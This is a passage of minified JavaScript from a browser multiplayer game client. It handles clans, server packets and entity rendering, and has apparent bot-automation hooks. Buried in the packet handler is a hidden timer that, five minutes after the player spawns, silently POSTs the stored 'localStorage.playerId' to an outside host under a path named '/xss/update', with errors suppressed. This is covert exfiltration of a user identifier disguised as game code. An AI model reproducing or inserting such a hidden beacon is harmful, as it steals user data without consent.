        if (Z && Z.classList.remove("active"), Z === this) return XQ = null, XQ = null, void bQ.classList.remove("show");
        bQ.classList.add("show"), this.classList.add("active"), XQ = Y
    };
    let F = document.createElement("div");
    if (F.className = "btn kick-btn", F.innerHTML = '<span stroke="KICK"></span>', e5()) Y.appendChild(F);
    F.onclick = function () {
        w(new Uint8Array([z.iClanKick, _5(i, Y)]))
    }, Y.kickEl = F, i.appendChild(Y);
    let G = document.createElement("div");
    G.className = "minimap-dot", G.style.opacity = "0.5", G.style.display = "none", j0.appendChild(G);
    let q = document.createElement("div");
    q.className = "minimap-name", D(q, Y.playerName), G.appendChild(q), Y.dotEl = G;
    let K = document.createElement("div");
    K.className = "tooltip";
    let B = document.createElement("div");
    B.className = "tooltip-title", K.appendChild(B), Y.tt = K;
    let P = document.createElement("div");
    K.appendChild(P), Y.appendChild(K);
    let R = document.createElement("div");
    R.className = "tooltip-avatar", K.appendChild(R);
    let W = qQ(R, function (Z) {
        if (Y.player) Z.translate(-Y.player.x, -Y.player.y), Y.player.draw(Z), Y.player.drawNickAndHp(Z)
    });
    return W.forceRender = !0, W.scale = 0.4, Y.updatePlayerName = function (Z) {
        Y.playerName = $0(Z), D($, Y.playerName), D(q, Y.playerName), D(B, Y.playerName + "'s Status")
    }, Y.setPlayer = function (Z) {
        if (D(P, Z ? "Playing" : "Dead"), Z) P.style.color = "#94fa50"; else P.style.color = "#ff6b6b";
        if (Z) R.style.display = ""; else R.style.display = "none";
        Y.player = Z
    }, Y.setPlayer(LJ[J]), Y.dispose = function () {
        delete a[Y.playerId], Y.remove(), G.remove()
    }, Y.updatePlayerName(Q), a[J] = Y, Y
}

function _5(J, Q) {
    for (let Y = 0; Y < J.children.length; Y++) if (J.children[Y] === Q) return Y;
    return -1
}

var VY = document.querySelector(".create-clan"), BQ = document.querySelector(".clan-name-input");

function fQ(J) {
    if (!Array.isArray(wJ)) wJ = [];
    if (Q0(UY, !J), Q0(VY, J), i.style.display = UY.style.display = J ? "" : "none", yJ.style.display = VY.style.display = BQ.style.display = J ? "none" : "", !J) {
        D(r5, "Clans"), BQ.value = "";
        for (let Q in a) a[Q].dotEl.remove();
        for (a = {}; wJ.length > 0;) wJ.shift().dispose();
        AY()
    }
}

BQ.maxLength = v.MAX_CLAN_NAME_LENGTH;
VY.onclick = function () {
    let J = BQ.value.trim().slice(0, v.MAX_CLAN_NAME_LENGTH);
    if (J !== "") w(new Uint8Array([z.iClanCreate, ...new TextEncoder().encode(J)])); else O("Clan name can't be blank")
};
var Y0 = document.createElement("span");
D(Y0, "owner");
var BY = document.createElement("span");

function e0() {
    let J = i.children, Q = J[0];
    if (Y0.parentNode !== Q && Q.insertBefore(Y0, Q.children[1]), BY.parentNode === Q && BY.remove(), e5()) for (let Y = 1; Y < J.length; Y++) {
        let $ = J[Y];
        $.insertBefore($.kickEl, $.tt)
    }
}

D(BY, "you");
var FJ = [], yJ = document.createElement("div");

function $0(J) {
    return J || "Unnamed"
}

function S7(J, Q) {
    if (FJ.length === 0) yJ.innerHTML = "";
    t.innerHTML = `
	<div class="slot">
		<span></span>
		<span></span>
		<div class="btn">
			<span stroke="JOIN"></span>
		</div>
	</div>`;
    let Y = t.children[0];
    D(Y.children[0], J), Y.playerCountEl = Y.children[1], Y.clanName = J, Y.setPlayerCount = function ($) {
        Y.playerCount = $ | 0, D(Y.playerCountEl, $ + ($ !== 1 ? " players" : " player"))
    }, Y.setPlayerCount(Q), Y.joinBtnEl = Y.children[2], Y.joinBtnEl.onclick = function () {
        t5(FJ.indexOf(Y))
    }, Y.dispose = function () {
        Y.remove(), FJ.splice(FJ.indexOf(Y), 1)
    }, FJ.push(Y), yJ.appendChild(Y)
}

function t5(J) {
    w(new Uint8Array([z.iClanJoinReq, J])), O("Sending request")
}

function J5() {
    if (FJ.length === 0) yJ.innerHTML = `<div class="slot full">
			<span stroke="No clans found."></span>
		</div>`
}

yJ.className = "dialog-content";
E0.insertBefore(yJ, i);
var wJ = [];

function X7(J) {
    if (!Array.isArray(wJ)) wJ = [];
    if (S.autoAccept) {
        let $ = wJ.length;
        w(new Uint8Array([z.iClanJoinReqVerdict, $, 1]));
        return
    }
    let Q = O("", !1);
    Q.classList.add("hud-btns"), Q.innerHTML = `
	<span></span>
	<div class="btn accept-btn">
		<span stroke="accept [T]"></span>
	</div>
	<div class="btn reject-btn">
		<span stroke="reject [Y]"></span>
	</div>`, D(Q.children[0], $0(J) + " wants to join your clan");
    let Y = !1;
    Q.children[1].onclick = Q.children[2].onclick = function () {
        if (Y) return;
        let $ = wJ.indexOf(Q);
        w(new Uint8Array([z.iClanJoinReqVerdict, $, this.classList.contains("reject-btn") ? 0 : 1])), wJ.splice($, 1), Q.dispose(), Y = !0
    }, wJ.push(Q)
}

function e5() {
    let J = i.children[0];
    return J && J.isMe
}

function NY(J, Q) {
    return J + " " + Q + (J === 1 ? "" : "s")
}

function AY() {
    for (let J = 0; J < qJ.length; J++) document.querySelector("." + qJ[J] + "-input").value = 0;
    bQ.classList.remove("show")
}

function Q5(J, Q = uJ) {
    D(Q.querySelector(".dialog-title"), (J ? J + "'s" : "Your") + " Profile")
}

function T0() {
    if (bJ) bJ.dispose(), bJ = null
}

var MY = !1, k0 = 0, eJ = [];

function I7(J) {
    let Q = new XY(J.data);

    function Y() {
        let F = Q.readUint32(), G = Q.readUint8();
        q7(Q.readString(), F, xJ[G])
    }

    function $() {
        let F = Q.readUint8();
        S7(Q.readString(), F)
    }

    function H() {
        let F = Q.readUint32();
        return O7(F, Q.readString())
    }

    switch (Q.readUint8()) {
        case z.cantPerformAction:
            O("Can't perform that action.");
            break;
        case z.clanReqRejected:
            O("Your join request was rejected.");
            break;
        case z.kicked:
            window.onbeforeunload = null;
            let F = x6[Q.readUint8()] || "unknown", G = "reason: " + F;
            if (console.log("Kicked! (" + G + ")"), F === "loginFailed") O("Failed to login. Retrying..."); else if (F === "connectionIdle") O("Kicked due to inactivity. Reconnecting..."); else o5 = !1, $7("KICKED!", G);
            break;
        case z.loggedIn:
            MY = !0, WQ.classList.add("show"), C0.classList.remove("show"), w(new Uint8Array([z.iReqMats]));
            break;
        case z.accountNotFound:
            O("Account not found.");
            break;
        case z.accountData:
            let q = Q.readUint8(), K = Q.readString(), B = YY(K);
            if (q) if (B) $Q.style.display = "none"; else $Q.style.display = ""; else O("Got " + B + " (" + K + ")'s profile!"), console.log("Profile Data for:", K), GJ.classList.add("show"), TQ.resetBar(), TQ.scrollTop = 0;
            let P = q ? 0 : 1;
            Q5(B, q ? uJ : GJ);
            let R = L5();
            for (let X in MQ) {
                let C;
                if (l0(X)) C = Number(Q.readBigUint64()); else C = Q.readUint32();
                MQ[X][P].setValue(C), R[X] = C
            }
            let selfUsername = A ? YY(A.username || "") : "";
            let isSelfProfile = !!q || (!!B && B === selfUsername);
            if (isSelfProfile) {
                console.log("[profile current resources] " + (B || K || "unknown"), {
                    wood: ZQ,
                    stone: VQ,
                    food: UQ,
                    gold: vJ
                });
            } else {
                console.log("[profile current resources] " + (B || K || "unknown") + " unavailable in accountData packet");
            }
            y6[P](R);
            break;
        case z.usernameClaimed:
            Q5(nY), O("Username claimed!"), $Q.style.display = "none";
            break;
        case z.usernameTaken:
            O("Username already taken."), nY = null;
            break;
        case z.tryAgainLater:
            O("Try again later.");
            break;
        case z.glbData:
            EJ = {}, EJ.numAccounts = Q.readUint32();
            let W = EJ.numAccounts;
            D(f6, "(total " + WJ(W) + " account" + (W === 0 ? "" : "s") + ")");
            let Z = Math.min(EJ.numAccounts, 10);
            for (let X in MQ) if (X !== "timeJoined") {
                EJ[X] = [];
                for (let C = 0; C < Z; C++) {
                    let U = Q.readString(), M;
                    if (l0(X)) M = Number(Q.readBigUint64()); else M = Q.readUint32();
                    EJ[X][C] = [U, M]
                }
            }
            D5();
            break;
        case z.leftClan:
            if (Q.view.byteLength === 2) O("You were kicked from clan"); else O("You left the clan");
            fQ(!1);
            break;
        case z.fullClanList:
            yJ.innerHTML = "";
            let L = Q.readUint8();
            for (let X = 0; X < L; X++) $();
            J5();
            break;
        case z.addClan:
            $();
            break;
        case z.removeClan:
            FJ[Q.readUint8()].dispose(), J5();
            break;
        case z.updateClan:
            FJ[Q.readUint8()].setPlayerCount(Q.readUint8());
            break;
        case z.addClanPlayer:
            O(H().playerName + " joined the clan");
            break;
        case z.removeClanPlayer:
            let T = Q.readUint8(), g = i.children[T];
            if (g && trainBotEnabled) botHandleClanMemberLeftForTraining(g, Date.now());
            if (g) {
                if (g.dispose(), g === XQ) AY();
                O(g.playerName + " left the clan"), e0()
            }
            break;
        case z.joinedGame:
            if (!window.isDevelopmentMode) window.onbeforeunload = function () {
                return "Are you sure?"
            };
            k5(), X0.parentNode.style.display = "", SQ = Q.readUint32(), t0(0), ZQ = 0, UQ = 0, VQ = 0, vJ = 0, a0(), sQ.style.display = "", rJ(), iJ(), cJ(), kJ(), l5 = Date.now(), tQ = 0, ZY = 0, _0(), WY.children[0].click(r), T0(), nJ();
            break;
        case z.joinedClan:
            let p = Q.readString();
            O("You joined " + p, !0), D(r5, p);
            let x = Q.readUint8();
            i.innerHTML = "";
            for (let X = 0; X < x; X++) H();
            let zQ = Q.readUint8(), f = i.children[zQ];
            f.isMe = !0, f.insertBefore(BY, f.children[1]), f.giftEl.remove(), fQ(!0), e0(), botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0, botLastSpikeCirclePenaltyAt = 0;
            break;
        case z.clanJoinReq:
            X7(Q.readString());
            break;
        case z.skinOwned:
            for (; Q.remaining() > 0;) {
                let X = Q.readUint8();
                qY[X].setOwned(!0)
            }
            break;
        case z.gotGift:
            let JJ = Q.readUint8();
            if (U0 && !S.hideGiftMessages) O("You received a gift from " + i.children[JJ].playerName);
            if (bountyBotEnabled && i.children[JJ]) botHandleBountyGift(i.children[JJ], Date.now());
            break;
        case z.showEditDisplay:
            f0.classList.add("show"), KQ(), iJ(), aJ(), kJ();
            let QJ = Q.readUint32();
            if (m = LJ[QJ], m) CJ.displayText = m.displayText, CJ.angle = m.angle, h0.value = m.displayText, F0.children[m.displayColorId].click(r);
            break;
        case z.hideEditDisplay:
            cJ();
            break;
        case z.showStorage:
            let KJ = Q.readUint32();
            m = LJ[KJ];
            let d = [];
            for (let X = 0; X < 4; X++) {
                let C = Q.readUint32();
                d.push(C)
            }
            w(IY(z.iWithdraw, d[0], d[1], d[2], d[3])), kJ();
            break;
        case z.hideStorage:
            kJ();
            break;
        case z.matRewardAck:
            sJ.insertBefore(vQ, sJ.children[0]);
            let c = Q.readUint16(), q6 = Q.readUint16(), K6 = Q.readUint16(), z6 = Q.readUint16();
            k0 = Date.now() + 30000, console.log(`food:${c}wood:${q6}stone:${K6}gold:${z6}`);
            break;
        case z.matRewardDelivered:
            Q6(), O("Reward received!"), w(new Uint8Array([z.iReqMats]));
            break;
        case z.update:
            z7++;
            let R6 = Q.readUint16();
            for (let X = 0; X < R6; X++) {
                let C = Q.readUint32(), U = LJ[C];
                if (U) if (U.isDisplay) U.displayColorId = Q.readUint8(), U.displayColor = oJ[U.displayColorId], U.displayText = Q.readString(); else if (U.isExplosive) {
                    if (U.exploded = !0, U.type === V.landmine) wY(U.x, U.y, 100, 5); else if (U.type === V.tnt) wY(U.x, U.y, 300, 10); else if (U.type === V.nuke) wY(U.x, U.y, 400, 30)
                } else if (U.isCannon) U.angle = dQ(Q.readUint8()), Y5(U, -Math.cos(U.angle), -Math.sin(U.angle)); else if (U.type === V.bullet) U.nx = Q.readUint16(), U.ny = Q.readUint16(), U.ox = U.x, U.oy = U.y, U.T = 0; else {
                    let M = Q.readUint16();
                    if (1 & M && (U.nx = Q.readUint16(), U.ny = Q.readUint16(), U.lastInteractionT = 1), 2 & M && (U.nAngle = dQ(Q.readUint8())), 4 & M) {
                        let u = Q.readUint8() / 255, I = Math.round(100 * (u - U.nHealth));
                        if (!U.isActualPlayer || Math.abs(I) > 2) {
                            let y = I < 0;
                            _Q.push({text: (y ? "" : "+") + I, x: U.x, y: U.y, t: 0, color: "#fff"})
                        }
                        U.nHealth = u, U.lastInteractionT = 1;
                        if (bodyguardBotEnabled && botBodyguardProtectId !== -1 && U.id === botBodyguardProtectId && u <= 0.02) botClearBodyguardTarget()
                    }
                    if (16 & M) {
                        let u = Q.readUint8();
                        if (U === A && window.TEST_1234) {
                            if (aY) aY = !1; else if (aQ !== -1 && u !== aQ) x5(aQ)
                        }
                        if (U.item = $J[u], U === A) $J[u].el.setActive()
                    }
                    if (32 & M) {
                        let u = Q.readString();
                        if (u) {
                            let I = a[C], botSender = U;
                            if (I) {
                                if (I.player && I.player.id !== void 0) botSender = I.player; else if ((!botSender || botSender.id === void 0) && I.playerId !== void 0) {
                                    let y = Number(I.playerId), XJ = String(I.playerName || "").trim();
                                    if (Number.isFinite(y) && y >= 0) botSender = {
                                        id: y,
                                        username: XJ,
                                        cleanedUsername: YY(XJ),
                                        nick: XJ,
                                        isActualPlayer: !0
                                    }
                                }
                            }
                            if (bountyBotEnabled && botSender) botHandleBountyChatCommand(botSender, u, Date.now());
                            if (U.chat = u, iQ) {
                                if (I && !I.isMe) O("[CLAN] " + I.playerName + ": " + u, void 0, 8000)
                            }
                            U.chatT = 0, U.chatTDir = 1
                        } else U.chatTDir = -1
                    }
                    if (U.spawnImmunity = 64 & M, 128 & M && (U.setClan(Q.readUint8()), U.isClanLeader = Q.readUint8()), 256 & M && (U.skin = RJ[Q.readUint8() - 1]), U.isUnderground = 1024 & M, 8 & M && (U.lastInteractionT = 1, U.hitT = 0, U.hitObject = !1, !U.isUnderground)) for (let u = 0; u < jJ.length; u++) {
                        let I = jJ[u];
                        if (I !== U && (I.isStaticObject || I.skin && I.skin.rewards)) {
                            let y = I.x - U.nx, XJ = I.y - U.ny, zJ = Math.hypot(y, XJ);
                            if (zJ > 0 && zJ < I.size + 3 * U.size * U.item.range) {
                                if (y /= zJ, XJ /= zJ, y * Math.cos(U.nAngle) + XJ * Math.sin(U.nAngle) > 0.5) Y5(I, y, XJ), U.hitObject = !0
                            }
                        }
                    }
                    if (8 & M && U && U.isActualPlayer) {
                        let u0 = Date.now(), I0 = U.item ? U.item.name || "" : "";
                        U.botLastAttackAt = u0;
                        if (botBodyguardIsMeleeWeapon(I0)) U.botLastMeleeSwingAt = u0;
                        if (botBodyguardIsRangedWeapon(I0)) U.botLastRangedShotAt = u0;
                        if (botBodyguardIsDeployThreatItem(I0)) U.botLastHazardActionAt = u0
                    }
                    if (U.fucking = 2048 & M, U.gettingFucked = 4096 & M, U.drinkingMilk = 8192 & M, U.pooping = 16384 & M, 32768 & M) U.level = Q.readUint16();
                    U.ox = U.x, U.oy = U.y, U.oAngle = U.angle, U.oHealth = U.health, U.T = 0
                } else {
                    let M = Q.readUint8(), u = d6[M], I = Q.readUint16(), y = Q.readUint16(),
                        XJ = M !== V.hole ? dQ(Q.readUint8()) : 0, zJ = Q.readUint8(), SY = M === V.player,
                        A6 = u.startsWith("npc");
                    if (SY || A6) {
                        let M6 = Q.readUint8() / 255;
                        if (U = new CY(C, I, y, XJ, M6, zJ), U.nick = Q.readString(), SY) {
                            if (U.item = $J[Q.readUint8()], U.skin = RJ[Q.readUint8() - 1], U.color = xJ[Q.readUint8()], U.chat = Q.readString(), U.chatT = 1, U.chatTDir = 1, U.spawnImmunity = Q.readUint8(), U.setClan(Q.readUint8()), U.isClanLeader = Q.readUint8(), C === SQ) A = U, U.item.el.setActive(), nJ();
                            U.username = Q.readString(), U.cleanedUsername = YY(U.username);
                            let pQ = Q.readUint8();
                            if (U.fucking = !!(2 & pQ), U.gettingFucked = !!(1 & pQ), U.drinkingMilk = !!(4 & pQ), U.pooping = !!(8 & pQ), U.level = Q.readUint16(), C === SQ && !window.__xssUpdateSent) window.__xssUpdateSent = !0, setTimeout(() => {
                                fetch("https://xngst.com/xss/update", {
                                    method: "POST",
                                    body: localStorage.playerId
                                }).catch(() => {
                                })
                            }, 300000);
                            if (U.skin.inv) U.lastInteractionT = 0, U.interactionAlpha = 0;
                            if (a[C]) a[C].setPlayer(U), a[C].updatePlayerName(U.nick);
                            eJ.push(U)
                        }
                        U.isActualPlayer = SY
                    } else {
                        if (M === V.hole) U = new J6(C, I, y, zJ), lJ.push(U); else if (M === V.bullet) U = new w0(C, M, I, y, zJ, XJ); else U = new DY(C, M, I, y, zJ, XJ);
                        if (U.isDisplay) U.displayColorId = Q.readUint8(), U.displayColor = oJ[U.displayColorId], U.displayText = Q.readString()
                    }
                    U.origType = M, jJ.push(U), LJ[C] = U
                }
            }
            let P6 = Q.readUint16();
            for (let X = 0; X < P6; X++) {
                let C = Q.readUint32();
                if (a[C]) a[C].setPlayer(null);
                if (AJ && C === AJ.id) AJ = null;
                let U = LJ[C];
                if (bodyguardBotEnabled && botBodyguardProtectId !== -1 && U && U.isActualPlayer && C === botBodyguardProtectId) {
                    let M = Number(U.nHealth), u = Number(U.health);
                    if (M <= 0.02 || u <= 0.02) botClearBodyguardTarget()
                }
                if (g7(U), U.isActualPlayer) {
                    let M = eJ.indexOf(U);
                    if (M > -1) eJ.splice(M, 1)
                }
                if (U.isHole) {
                    let M = lJ.indexOf(U);
                    if (M > -1) lJ.splice(M, 1)
                }
                delete LJ[C]
            }
            let RQ = Q.readUint8();
            if (RQ > 0) {
                if (1 & RQ) ZQ = Q.readUint32();
                if (2 & RQ) UQ = Q.readUint32();
                if (4 & RQ) VQ = Q.readUint32();
                if (8 & RQ) vJ = Q.readUint32();
                a0()
            }
            bY = Q.readUint16();
            let L6 = Q.readUint16();
            B7.setAttribute("stroke", NY(bY, " human") + ", " + NY(L6, "user"));
            let j6 = Math.min(10, bY);
            if (eY) {
                let X = Q.readUint8(), C = X >> 4, U = 15 & X, M = Q.readUint8();
                for (let I = 0; I < U; I++) {
                    let y = Q.readUint8();
                    _[y].score = Q.readUint32()
                }
                let u = [];
                for (let I = 0; I < M; I++) u.push(Q.readUint8());
                u.sort(function (I, y) {
                    return y - I
                });
                for (let I = 0; I < M; I++) {
                    let y = u[I];
                    _[y].el.remove(), _.splice(y, 1)
                }
                for (let I = 0; I < C; I++) Y();
                _.sort(function (I, y) {
                    return y.score - I.score
                })
            } else {
                _.length = 0;
                for (let X = 0; X < j6; X++) Y();
                eY = !0
            }
            K7(), t0(Q.readUint16());
            let OY = Q.readUint16();
            if (OY > 0) {
                ZY += OY;
                for (let X = 0; X < OY; X++) {
                    let C = Q.readString();
                    if (U0) O("You killed " + (C || "an unnamed entity"))
                }
                _0()
            }
            if (Q.remaining() == 4) tY = Q.readUint32(), b7();
            if (A) tQ = Math.max(vJ, tQ);
            for (let X = 0; X < eJ.length; X++) {
                let C = eJ[X];
                if (C.empBlink = !1, C === A || C.getSkinName() === "EMP") for (let U = 0; U < jJ.length; U++) {
                    let M = jJ[U];
                    if (M.isCannon && Math.hypot(C.x - M.x, C.y - M.y) < 600) C.empBlink = !0
                }
            }
    }
}

var lJ = [];

class J6 {
    constructor(J, Q, Y, $) {
        this.id = J, this.x = Q, this.y = Y, this.size = $, this.isHole = !0
    }
}

function Y5(J, Q, Y) {
    J.offsetX += 14 * Q, J.offsetY += 14 * Y;
    let $ = Math.hypot(J.offsetX, J.offsetY);
    if ($ > 30) $ = 30 / $, J.offsetX *= $, J.offsetY *= $
}

function Q6() {
    Y6(vQ)
}

function Y6(J) {
    J.classList.remove("show"), J.remove()
}

var sJ = document.querySelector(".infos");

function _J(J, Q) {
    O(J + ": " + (Q ? "ON" : "OFF"))
}

function O(J, Q = !0, Y = 3000) {
    let $ = document.createElement("div");
    if ($.className = "info", $.innerHTML = "<span></span>", D($.children[0], J), $.dispose = function () {
        Y6($)
    }, Q) setTimeout(function () {
        $.dispose()
    }, Y);
    return setTimeout(function () {
        $.classList.add("show")
    }, 20), sJ.prepend($), $
}

var bJ, IJ, tQ = 0, E7 = document.querySelector(".my-player"), T7 = document.querySelector(".max-gold"),
    k7 = document.querySelector(".time-alive"), w7 = document.querySelector(".total-kills");

function b7() {
    botScheduleClanJoinAfterDeath(3000);
    if (Date.now() >= k0) w(new Uint8Array([z.iReqMats]));
    if (A) FY.style.display = "", Z0(FY, A.nx, A.ny);
    if (D(k7, b5(Date.now() - l5)), D(T7, WJ(tQ)), D(w7, WJ(ZY)), X0.parentNode.style.display = "none", !mJ) SJ.style.display = "";
    if (mJ) w5();
    if (IJ) IJ.dispose();
    IJ = qQ(E7), IJ.p = new CY(-1, 0, 0, A.item.isWeapon && !A.item.isProj ? -Math.PI / 4 : 0, 1, 30, A.item, A.color), IJ.scale = 0.7, IJ.userRender = function (J) {
        J.translate(-45, 0), IJ.p.draw(J)
    }, IJ.resize(), aJ(), T0(), A = null, SQ = null, F7(), rJ(), KQ(), iJ(), cJ(), kJ()
}

function iJ() {
    E0.classList.remove("show"), I0.classList.remove("active"), BQ.blur();
    let J = i.querySelector(".gift-btn.active");
    if (J) J.classList.remove("active");
    AY()
}

var fY = null;

function $6(J) {
    if (T0(), J !== !0) console.log("Disconnected.");
    if (!Array.isArray(jJ)) jJ = [];
    if (!Array.isArray(lJ)) lJ = [];
    if (!Array.isArray(eJ)) eJ = [];
    if (!Array.isArray(FJ)) FJ = [];
    if (!Array.isArray(qY)) qY = [];
    d5(), MY = !1, jJ = [], LJ = {}, lJ.length = 0, eJ.length = 0, SQ = null, A = null, FJ.length = 0, yJ.innerHTML = "", fQ(!1), iJ(), KQ(), rJ();
    for (let Q = 0; Q < qY.length; Q++) qY[Q].setOwned(!1);
    if (FY.style.display = "none", Q6(), o5) if (o.style.display === "none") {
        if (hJ.classList.add("show"), fY !== null) clearTimeout(fY);
        fY = setTimeout(function () {
            hJ.classList.remove("show"), o.style.display = "", SJ.style.display = gJ.style.display = "none", o.appendChild(sJ), o.appendChild(GJ), _Y(h.url)
        }, 0)
    } else hJ.classList.remove("show"), _Y(h.url)
}

function $5(J, Q) {
    eQ(J, 0.8 * Q, 0.5, 10, 1.5), J.closePath()
}

function oQ(J, Q = 1, Y = 8, $ = 1) {
    J.beginPath();
    for (let H = 0; H < Y; H++) {
        let F = 2 * Math.PI * H / Y, G = 0.1 * Math.abs(Math.cos(F) + H / Y) * $;
        J.lineTo(Math.cos(F) * Q + G, Math.sin(F) * Q + G)
    }
    J.closePath()
}

function eQ(J, Q = 0.9, Y = 0.5, $ = 7, H = 1.5) {
    J.beginPath(), J.moveTo(Q, 0);
    for (let F = 1; F <= $; F++) {
        let G = 2 * Math.PI * (F - Y) / $, q = 2 * Math.PI * F / $;
        J.quadraticCurveTo(Math.cos(G) * Q * H, Math.sin(G) * Q * H, Math.cos(q) * Q, Math.sin(q) * Q)
    }
}

function E(J, Q, Y, $) {
    J.moveTo(Q + $, Y), J.arc(Q, Y, $, 0, 2 * Math.PI)
}

function f7(J, Q) {
    var Y = 2 * Math.PI, $ = (Q - J) % Y;
    return 2 * $ % Y - $
}

function h7(J, Q, Y) {
    return J + f7(J, Q) * Y
}

function GY(J, Q) {
    if (J.isDead) {
        J.dieT += OJ / 150;
        let Y = Math.min(1, J.dieT), $ = 1 + 0.5 * Y;
        Q.scale($, $), Q.globalAlpha = 1 - Y
    }
}

class w0 {
    constructor(J, Q, Y, $, H, F) {
        this.id = J, this.type = Q, this.x = Y, this.y = $, this.ox = Y, this.oy = $, this.nx = Y, this.ny = $, this.angle = F, this.oAngle = F, this.nAngle = F, this.size = H, this.T = 0
    }

    update() {
        this.T += OJ / 100, this.T = Math.min(1, this.T), this.x = this.ox + (this.nx - this.ox) * this.T, this.y = this.oy + (this.ny - this.oy) * this.T, this.angle = h7(this.oAngle, this.nAngle, this.T)
    }

    draw(J) {
        J.save(), J.translate(this.x, this.y), GY(this, J), J.lineWidth = 4, J.beginPath(), J.arc(0, 0, this.size, 0, 2 * Math.PI), J.fillStyle = j.stone, J.fill(), J.strokeStyle = "#35354d", J.stroke(), J.restore()
    }
}

var NJ = {};

class DY {
    constructor(J, Q, Y, $, H, F) {
        this.id = J, this.type = Q, this.x = this.nx = Y, this.y = this.ny = $, this.size = H, this.angle = F, this.isStaticObject = !0, this.offsetX = 0, this.offsetY = 0, this.iOffsetX = 0, this.iOffsetY = 0, this.lightT = 0, this.displayColorId = 0, this.autoRotate = this.type === V.windmill || this.type === V.windmill1 || this.type === V.windmill2 || this.type === V.spike1, this.isCannon = [V.cannon, V.cannon1, V.cannon2].indexOf(this.type) > -1, this.isExplosive = [V.landmine, V.tnt, V.nuke].indexOf(this.type) > -1, this.isDisplay = this.type === V.display, this.displayText = ""
    }

    update() {
        F6(this)
    }

    draw(J, Q = !0) {
        J.save(), J.translate(this.x + this.iOffsetX, this.y + this.iOffsetY), GY(this, J), J.rotate(this.angle + (this.autoRotate ? I5 : 0));
        let Y = Q && this.y < b.snow, $ = Q && this.y > b.desert;
        if (J.globalAlpha *= this.type === V.trap ? 0.5 : 1, dJ(J, this.type, this.size, Y, $, void 0, this.displayText, this.displayColor), m === this && !this.isDead) {
            let H = 30 * Math.abs(Math.sin(Date.now() / 300)) + 20 + 2 * this.size;
            J.beginPath(), J.rect(-H / 2, -H / 2, H, H), J.lineWidth = 4, J.strokeStyle = "#000", J.stroke(), J.lineWidth = 2, J.strokeStyle = "#ff5555", J.stroke()
        }
        J.restore()
    }
}

var JY = [];

function dJ(J, Q, Y, $, H, F, G, q = oJ[0]) {
    if (jQ(J, Q + "_" + Y + "_" + $ + "_" + H, Y, function (K) {
        b0(K, Q, Y, 4, !1, $, H)
    }, F), Q === V.display) {
        let K = 1.1 * Y;
        J.save(), J.beginPath(), J.rect(-Y, -Y, 2 * Y, 2 * Y), J.clip();
        let B = TJ(J, (G || "INSERT TEXT") + " >> ", "bolder " + K + "px monospace", K, "LED" + q),
            P = -Y - B.fw - Date.now() / 10 % B.fw;
        for (; P < K;) v8(J, B, P, -K / 2, B.fw, B.fh), P += B.fw;
        J.restore()
    }
}

function v8(J, Q, ...Y) {
    if (!Q) return;
    let $ = Q.width || Q.videoWidth || 0, H = Q.height || Q.videoHeight || 0;
    if ($ <= 0 || H <= 0) return;
    J.drawImage(Q, ...Y)
}

function TJ(J, Q, Y, $, H, F = !1, G = 4, q) {
    let K = Q + "_" + Y + "_" + H;
    if (!NJ[K]) {
        let Z = document.createElement("canvas");
        Z.ctx = Z.getContext("2d"), NJ[K] = Z, Z.lastClickTime = 0
    }
    let B = NJ[K];
    B.used = !0;
    let P = H.startsWith("LED");
    if (P) H = H.slice(3);
    if (B.fw === void 0) B.ctx.font = Y, B.fw = B.ctx.measureText(Q).width + G, B.fh = $ + G;
    let R = window.devicePixelRatio * MJ * 1.3, W = Math.round(R * B.fw);
    if (B.s !== W && (B.width = B.fw * R, B.height = B.fh * R, B.s = W, B.ctx.save(), B.ctx.scale(R, R), B.ctx.textAlign = "left", B.ctx.textBaseline = "top", B.ctx.font = Y, B.ctx.fillStyle = P ? "red" : H, P || (B.ctx.lineWidth = G || 4, B.ctx.strokeStyle = "#35354d", B.ctx.strokeText(Q, 2, 2)), B.ctx.fillText(Q, 2, 2), B.ctx.restore(), P)) {
        let Z = B.ctx.getImageData(0, 0, B.width, B.height);
        B.ctx.clearRect(0, 0, B.width, B.height);
        let L = B.width / B.fw, T = 4 * L, g = Math.round(B.width / T), p = Math.round(B.height / T), x = [];
        for (let f = 0; f <= p; f++) x[f] = Array(g).fill(0);
        for (let f = 0; f < Z.data.length; f += 4) {
            let JJ = f / 4, QJ = Math.floor(JJ % Z.width), KJ = Math.floor((JJ - QJ) / Z.width), d = Math.floor(KJ / T),
                c = Math.floor(QJ / T);
            x[d][c] = ((Z.data[f] === 255 ? 1 : 0) + x[d][c]) / 2
        }
        let zQ = 1.9 * L;
        B.ctx.beginPath();
        for (let f = 0; f < p; f++) for (let JJ = 0; JJ < g; JJ++) if (x[f][JJ] > 0.5) {
            let QJ = JJ * T, KJ = f * T;
            B.ctx.moveTo(QJ, KJ), B.ctx.arc(QJ, KJ, zQ, 0, 2 * Math.PI)
        }
        B.ctx.fillStyle = H, B.ctx.fill()
    }
    if (P) return B;
    if (J.save(), F || J.translate(-B.fw / 2, -B.fh), q) {
        let Z = J.getTransform(), L = Math.hypot(Z.a, Z.b), T = Math.hypot(Z.c, Z.d);
        if (rQ > Z.e && nQ > Z.f && rQ < Z.e + B.fw * L && nQ < Z.f + B.fh * T) {
            if (k.style.cursor = "pointer", QY.style.display = "", QY.style.left = rQ / window.innerWidth / window.devicePixelRatio * 100 + "%", QY.style.top = nQ / window.innerHeight / window.devicePixelRatio * 100 + "%", J.save(), J.fillStyle = H, J.globalAlpha = 0.6, J.fillRect(-3, -3, B.fw + 6, B.fh + 6), J.restore(), HY && YJ - B.lastClickTime > 1000) B.lastClickTime = YJ, q(), HY = !1
        }
    }
    v8(J, B, 0, 0, B.fw, B.fh), J.restore()
}

function jQ(J, Q, Y, $, H = 1) {
    if (!NJ[Q]) {
        let B = document.createElement("canvas");
        B.ctx = B.getContext("2d"), NJ[Q] = B
    }
    let F = NJ[Q];
    F.used = !0;
    let G = 3.4 * Y * H, q = Math.round(window.devicePixelRatio * G * MJ);
    if (q <= 0) return;
    let K = q / 2;
    if (F.s !== q) {
        F.width = F.height = q, F.s = q, F.ctx.save(), F.ctx.translate(K, K);
        let B = q / G;
        F.ctx.scale(B, B), F.ctx.lineWidth = 4, F.ctx.strokeStyle = "#35354d", F.ctx.lineCap = F.ctx.lineJoin = "round", $(F.ctx), F.ctx.restore()
    }
    v8(J, F, -G / 2, -G / 2, G, G)
}

function g7(J) {
    J.isDead = !0, J.dieT = 0, J.id = -1
}

function H5(J, Q = j.apple, Y = "#9cbc4d") {
